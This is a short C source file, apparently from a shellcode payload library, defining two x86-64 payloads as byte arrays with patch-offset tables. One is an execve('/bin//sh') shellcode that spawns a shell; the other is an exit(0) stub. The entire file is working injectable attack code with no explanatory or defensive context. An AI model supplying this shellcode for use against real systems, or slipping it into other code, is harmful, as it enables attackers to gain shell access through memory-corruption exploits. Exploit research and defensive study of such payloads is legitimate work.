#include "payload.h"

static const unsigned char x64execvebytes[] = {
    0x48, 0x31, 0xf6, 0x56, 0x48, 0xbf, 0x2f, 0x62,
    0x69, 0x6e, 0x2f, 0x2f, 0x73, 0x68, 0x57, 0x48,
    0x89, 0xe7, 0x48, 0x31, 0xd2, 0xb0, 0x3b, 0x0f,
    0x05
};

static const struct offsetentry x64execveoffsets[] = {
    { "path", 6 },
    { "syscall", 23 }
};

const struct payload payloadx64execve = {
    "x64",
    "execve",
    x64execvebytes,
    sizeof x64execvebytes,
    "execve /bin//sh via syscall, argv NULL, envp NULL",
    x64execveoffsets,
    sizeof x64execveoffsets / sizeof x64execveoffsets[0]
};

static const unsigned char x64exitbytes[] = {
    0x48, 0x31, 0xff, 0x48, 0x31, 0xc0, 0xb0, 0x3c,
    0x0f, 0x05
};

static const struct offsetentry x64exitoffsets[] = {
    { "syscall", 8 }
};

const struct payload payloadx64exit = {
    "x64",
    "exit",
    x64exitbytes,
    sizeof x64exitbytes,
    "exit(0) via syscall",
    x64exitoffsets,
    sizeof x64exitoffsets / sizeof x64exitoffsets[0]
};
